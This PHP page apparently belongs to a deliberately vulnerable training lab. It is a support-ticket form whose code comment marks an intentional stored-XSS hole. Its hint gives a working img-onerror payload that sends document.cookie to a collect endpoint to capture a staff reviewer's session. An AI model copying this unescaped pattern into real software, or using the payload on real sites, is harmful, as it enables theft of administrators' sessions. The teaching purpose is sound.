<?php
require_once __DIR__ . '/layout.php';
page_head('Support');
$done = false;
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $subject = trim($_POST['subject'] ?? '');
    $body    = $_POST['body'] ?? '';
    $u = current_user();
    $author = $u ? $u['username'] : 'guest';
    if ($subject !== '' && $body !== '') {
        // VULN: body stored verbatim, later rendered unescaped in the staff
        // ticket view -> stored XSS that fires in an admin's browser.
        $st = db()->prepare('INSERT INTO tickets (subject, body, author, created) VALUES (?,?,?,?)');
        $st->execute([$subject, $body, $author, date('Y-m-d H:i')]);
        $done = true;
    }
}
?>
<header><h1>Open a support ticket</h1><p>A staff member reviews new tickets throughout the day.</p></header>

<?php if ($done): ?>
  <p class="callout ok"><strong>Submitted</strong> Support will take a look shortly.</p>
<?php endif; ?>

<form method="post" class="card">
  <div class="field">
    <label for="s">Subject</label>
    <input id="s" type="text" name="subject" autofocus>
  </div>
  <div class="field">
    <label for="b">Describe your issue</label>
    <textarea id="b" name="body"></textarea>
  </div>
  <button type="submit">Submit ticket</button>
</form>
<?php hint('Staff open this in an admin page that prints your message as raw HTML. Put a beacon in the body: <code>&lt;img src=x onerror="new Image().src=\'/collect.php?c=\'+encodeURIComponent(document.cookie)"&gt;</code>, then watch <a href="/collected.php">collected.php</a> (staff review about every 20s).'); ?>
<?php page_foot();
